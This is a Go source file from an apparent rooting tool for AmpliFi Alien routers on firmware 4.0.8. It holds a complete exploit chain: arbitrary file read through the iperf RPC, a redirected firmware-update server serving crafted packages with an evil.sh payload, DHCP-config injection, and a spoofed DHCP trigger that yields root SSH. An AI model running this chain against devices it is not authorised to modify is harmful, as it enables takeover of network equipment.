package main

// Root access on stock AmpliFi Alien firmware 4.0.8.
// Ported from alien_installer/rooting.py (local method from
// DSGM-GMSD/amplifi-alien-root). Only iperf3 is required on this computer;
// packaged Go builds embed it (see tools.go).

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

const (
	defaultUpdateURL     = "https://www.ubnt.com/update/amplifi/check/"
	defaultUpdateChannel = "stable"
)

func missingRootTools() []string {
	missing := []string{}
	if !iperf3Present() {
		missing = append(missing, "iperf3")
	}
	return missing
}

type rootPackageState struct {
	mu       sync.Mutex
	pcIP     string
	port     int
	packages map[string][]byte
	pkg      string
	version  string
}

func (s *rootPackageState) setPackage(pkg, version string) {
	s.mu.Lock()
	s.pkg = pkg
	s.version = version
	s.mu.Unlock()
}

func (s *rootPackageState) handle(w http.ResponseWriter, r *http.Request) {
	if r.Method != "GET" {
		w.WriteHeader(http.StatusNotFound)
		return
	}
	path := r.URL.Path
	s.mu.Lock()
	pcIP, port, pkg, version := s.pcIP, s.port, s.pkg, s.version
	packages := make(map[string][]byte, len(s.packages))
	for k, v := range s.packages {
		packages[k] = v
	}
	s.mu.Unlock()
	if strings.TrimRight(path, "/") == "/check" {
		payload := map[string]any{
			"filterdns": map[string]any{
				"version": version,
				"file":    fmt.Sprintf("http://%s:%d/%s", pcIP, port, pkg),
			},
		}
		body, err := marshalCompact(payload)
		if err != nil {
			w.WriteHeader(http.StatusInternalServerError)
			return
		}
		body = append(body, '\n')
		w.Header().Set("Content-Type", "application/json")
		w.Header().Set("Content-Length", strconv.Itoa(len(body)))
		_, _ = w.Write(body)
		return
	}
	key := strings.TrimLeft(path, "/")
	if body, ok := packages[key]; ok {
		w.Header().Set("Content-Type", "application/octet-stream")
		w.Header().Set("Content-Length", strconv.Itoa(len(body)))
		_, _ = w.Write(body)
		return
	}
	w.WriteHeader(http.StatusNotFound)
}

func rpcSession(host, password string) (*alienSession, error) {
	session := newAlienSession(host, 9016, 20*time.Second, "admin", 1)
	if err := session.connect(password); err != nil {
		session.close()
		return nil, err
	}
	return session, nil
}

func resetUpdateConfig(host, password string) error {
	session, err := rpcSession(host, password)
	if err != nil {
		return err
	}
	defer session.close()
	stamp := strconv.FormatInt(time.Now().UnixMicro(), 10)
	_, err = session.call("FwUpdate", "SetFwUpdateConfig", map[string]any{
		"distributed_config": map[string]any{"LastUpdateTimestamp": stamp},
		"fw_update_config": map[string]any{
			"url":     defaultUpdateURL,
			"channel": defaultUpdateChannel,
		},
	})
	return err
}

type asyncCall struct {
	mu       sync.Mutex
	err      error
	finished bool
	ch       chan struct{}
}

func (a *asyncCall) record(err error) {
	a.mu.Lock()
	a.err = err
	a.finished = true
	a.mu.Unlock()
	close(a.ch)
}

func (a *asyncCall) snapshot() (bool, error) {
	a.mu.Lock()
	defer a.mu.Unlock()
	return a.finished, a.err
}

// reverseRead reads a router file with Device.RunIperf and a local iperf3 client.
func reverseRead(host, password, remotePath, localPath string, timeout time.Duration) ([]byte, error) {
	if timeout <= 0 {
		timeout = 25 * time.Second
	}
	iperf3, _, err := resolveIperf3()
	if err != nil {
		return nil, rerr("iperf3 is required on this computer for the root step")
	}
	call := &asyncCall{ch: make(chan struct{})}
	go func() {
		session, err := rpcSession(host, password)
		if err != nil {
			call.record(err)
			return
		}
		defer session.close()
		_, err = session.call("Device", "RunIperf", map[string]any{
			"timeout": 45,
			"args":    []any{"-s", "-p", "5201", "-1", "-F", remotePath},
		})
		call.record(err)
	}()
	// Give the router-side iperf3 server time to listen. Do not probe the port
	// with a TCP connection: -1 accepts one client and would exit immediately.
	time.Sleep(2500 * time.Millisecond)
	if finished, err := call.snapshot(); finished && err != nil {
		return nil, rerrf("Router iperf3 server failed: %v", err)
	}
	if err := os.Remove(localPath); err != nil && !os.IsNotExist(err) {
		_ = os.Remove(localPath)
	}
	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()
	cmd := exec.CommandContext(ctx, iperf3, "-c", host, "-p", "5201", "-t", "1", "-R", "-F", localPath)
	var stdout, stderr bytes.Buffer
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr
	runErr := cmd.Run()
	select {
	case <-call.ch:
	case <-time.After(10 * time.Second):
	}
	if finished, err := call.snapshot(); finished && err != nil {
		return nil, rerrf("Router read-back failed: %v", err)
	}
	if ctx.Err() == context.DeadlineExceeded {
		return nil, fmt.Errorf("Command 'iperf3' timed out after %.0f seconds", timeout.Seconds())
	}
	if runErr != nil || !fileExists(localPath) {
		detail := ""
		lines := strings.Split(strings.TrimSpace(stderr.String()), "\n")
		for i := len(lines) - 1; i >= 0; i-- {
			if t := strings.TrimSpace(lines[i]); t != "" {
				detail = t
				break
			}
		}
		if detail == "" {
			if runErr != nil {
				detail = runErr.Error()
			} else {
				detail = "no output file"
			}
		}
		return nil, rerrf("iperf3 read-back failed: %s", detail)
	}
	data, err := os.ReadFile(localPath)
	if err != nil {
		return nil, err
	}
	return data, nil
}

func ip4Bytes(ip string) []byte {
	parsed := net.ParseIP(ip).To4()
	if parsed == nil {
		return []byte{0, 0, 0, 0}
	}
	return parsed
}

func subnetIP(host string, last string) string {
	parts := strings.Split(host, ".")
	if len(parts) < 3 {
		return "255.255.255." + last
	}
	return strings.Join(append(parts[:3:3], last), ".")
}

func buildDHCPPacket(msgType byte, mac []byte, xid uint32, reqIP, serverIP string) []byte {
	p := make([]byte, 240)
	p[0] = 1 // BOOTREQUEST
	p[1] = 1 // Ethernet
	p[2] = 6 // MAC length
	binary.BigEndian.PutUint32(p[4:8], xid)
	binary.BigEndian.PutUint16(p[10:12], 0x8000) // broadcast flag
	copy(p[28:34], mac)
	copy(p[236:240], []byte{99, 130, 83, 99}) // magic cookie
	opts := []byte{53, 1, msgType}
	opts = append(opts, 50, 4)
	opts = append(opts, ip4Bytes(reqIP)...)
	opts = append(opts, 54, 4)
	opts = append(opts, ip4Bytes(serverIP)...)
	opts = append(opts, 55, 3, 1, 3, 6, 255)
	return append(p, opts...)
}

func listenBroadcastUDP(pcIP string) (*net.UDPConn, error) {
	lc := net.ListenConfig{
		Control: func(_ string, _ string, c syscall.RawConn) error {
			var sockErr error
			if err := c.Control(func(fd uintptr) {
				sockErr = setBroadcast(fd)
			}); err != nil {
				return err
			}
			return sockErr
		},
	}
	pc, err := lc.ListenPacket(context.Background(), "udp4", net.JoinHostPort(pcIP, "0"))
	if err != nil {
		return nil, err
	}
	return pc.(*net.UDPConn), nil
}

func sendDHCPRequest(host, pcIP string) {
	reqIP := subnetIP(host, "222")
	bcast := subnetIP(host, "255")
	mac := []byte{0x02, 0x00, 0xde, 0xad, 0xbe, 0xef}
	var xidBytes [4]byte
	_, _ = rand.Read(xidBytes[:])
	xid := binary.BigEndian.Uint32(xidBytes[:])
	targets := []struct {
		host string
		port int
	}{{host, 67}, {bcast, 67}, {"255.255.255.255", 67}}
	for _, dest := range targets {
		conn, err := listenBroadcastUDP(pcIP)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[!] %s:%d: %v\n", dest.host, dest.port, err)
			time.Sleep(300 * time.Millisecond)
			continue
		}
		pkt := buildDHCPPacket(3, mac, xid, reqIP, host)
		if _, err := conn.WriteToUDP(pkt, &net.UDPAddr{IP: net.ParseIP(dest.host), Port: dest.port}); err != nil {
			fmt.Fprintf(os.Stderr, "[!] %s:%d: %v\n", dest.host, dest.port, err)
		}
		_ = conn.Close()
		time.Sleep(300 * time.Millisecond)
	}
}

func runRootMethod(host, pcIP, password string, log func(level, text string)) (err error) {
	missing := missingRootTools()
	if len(missing) > 0 {
		return rerr("Missing tools for the root step: " + strings.Join(missing, ", "))
	}
	if password == "" {
		return rerr("The router admin password is required for the root step")
	}
	workDir, err := os.MkdirTemp("", "alien-root-")
	if err != nil {
		return err
	}
	var srv *http.Server
	resetNeeded := false
	defer func() {
		if srv != nil {
			_ = srv.Close()
		}
		if resetNeeded {
			_ = resetUpdateConfig(host, password)
		}
		_ = os.RemoveAll(workDir)
	}()

	log("info", "Reading the original DHCP configuration")
	dhcpPath := filepath.Join(workDir, "dhcp.orig")
	dhcpBase, err := reverseRead(host, password, "/etc/config/dhcp", dhcpPath, 25*time.Second)
	if err != nil {
		return err
	}
	if !bytes.Contains(dhcpBase, []byte("config odhcpd 'odhcpd'")) {
		return rerr("The file at /etc/config/dhcp does not have the expected odhcpd section")
	}

	log("info", "Building the two temporary update packages")
	now := time.Now().Unix()
	versionA := fmt.Sprintf("9.9.%d", int(now)%700+100)
	versionB := fmt.Sprintf("9.9.%d", int(now)%700+101)
	_, pkgA, _, err := buildRunA(payloadScript, versionA, defaultFilterKey)
	if err != nil {
		return err
	}
	_, pkgB, err := buildRunB(dhcpBase, versionB, defaultFilterKey)
	if err != nil {
		return err
	}
	state := &rootPackageState{
		pcIP:     pcIP,
		packages: map[string][]byte{"pkgA.bin": pkgA, "pkgB.bin": pkgB},
		pkg:      "pkgA.bin",
		version:  versionA,
	}
	ln, err := net.Listen("tcp4", net.JoinHostPort(pcIP, "0"))
	if err != nil {
		return rerrf("Cannot listen on PC address %s. Check the PC LAN IP and firewall.", pcIP)
	}
	port := ln.Addr().(*net.TCPAddr).Port
	state.port = port
	srv = &http.Server{Handler: http.HandlerFunc(state.handle)}
	go func() { _ = srv.Serve(ln) }()
	log("info", fmt.Sprintf("Serving update files on %s:%d", pcIP, port))

	session, err := rpcSession(host, password)
	if err != nil {
		return err
	}
	resetNeeded = true
	stepErr := func() error {
		defer session.close()
		url := fmt.Sprintf("http://%s:%d/check/", pcIP, port)
		stamp := strconv.FormatInt(time.Now().UnixMicro(), 10)
		if _, err := session.call("FwUpdate", "SetFwUpdateConfig", map[string]any{
			"distributed_config": map[string]any{"LastUpdateTimestamp": stamp},
			"fw_update_config":   map[string]any{"url": url, "channel": "beta"},
		}); err != nil {
			return err
		}
		log("info", "Run A: requesting the temporary package")
		if _, err := session.call("FwUpdate", "CheckForFwUpdate", map[string]any{}); err != nil {
			return err
		}
		scriptPath := filepath.Join(workDir, "evilA.sh")
		payloadHash := sha256Bytes(payloadScript)
		deadline := time.Now().Add(30 * time.Second)
		matched := false
		for time.Now().Before(deadline) {
			time.Sleep(2 * time.Second)
			if _, err := reverseRead(host, password, "/tmp/dns-filter-db/tools/evil.sh", scriptPath, 25*time.Second); err != nil {
				if isRouterError(err) {
					continue
				}
				return err
			}
			if fileExists(scriptPath) {
				if digest, err := sha256File(scriptPath); err == nil && digest == payloadHash {
					matched = true
					break
				}
			}
		}
		if !matched {
			return rerr("Run A did not extract the expected script. The stock firmware may differ from 4.0.8.")
		}

		log("info", "Run B: applying the temporary DHCP trigger")
		state.setPackage("pkgB.bin", versionB)
		if _, err := session.call("FwUpdate", "CheckForFwUpdate", map[string]any{}); err != nil {
			return err
		}
		dhcpAfter := filepath.Join(workDir, "dhcp.after")
		deadline = time.Now().Add(25 * time.Second)
		changed := false
		for time.Now().Before(deadline) {
			time.Sleep(2 * time.Second)
			if _, err := reverseRead(host, password, "/etc/config/dhcp", dhcpAfter, 25*time.Second); err != nil {
				if isRouterError(err) {
					continue
				}
				return err
			}
			data, err := os.ReadFile(dhcpAfter)
			if err != nil {
				continue
			}
			if bytes.Contains(data, []byte("leasetrigger")) && bytes.Contains(data, []byte("dns-filter-db")) {
				changed = true
				break
			}
		}
		if !changed {
			return rerr("Run B did not change /etc/config/dhcp as expected")
		}
		return nil
	}()
	if stepErr != nil {
		return stepErr
	}

	log("info", "Restarting DHCP and triggering the root payload")
	cookie, _, err := stockWebLogin(host, password, 40*time.Second)
	if err != nil {
		return err
	}
	if _, err := stockRestartDHCP(host, cookie); err != nil {
		return err
	}
	sendDHCPRequest(host, pcIP)

	deadline := time.Now().Add(20 * time.Second)
	var rootSSH *routerSSH
	for time.Now().Before(deadline) {
		time.Sleep(1 * time.Second)
		if !tcpOpen(host, 22, 1500*time.Millisecond) {
			continue
		}
		ssh, _ := trySSHLogin(host, password, []string{"ubnt"}, 5*time.Second)
		if ssh != nil {
			rc, out, _, err := ssh.run("id -u", 10*time.Second)
			if err == nil && rc == 0 && strings.TrimSpace(out) == "0" {
				rootSSH = ssh
				break
			}
			ssh.close()
		}
	}
	if rootSSH == nil {
		return rerr("SSH did not come up as root. Check the router and try again.")
	}
	rootSSH.close()
	if err := resetUpdateConfig(host, password); err != nil {
		return err
	}
	resetNeeded = false
	log("ok", "Root SSH is ready on stock 4.0.8 (user ubnt, uid 0)")
	return nil
}
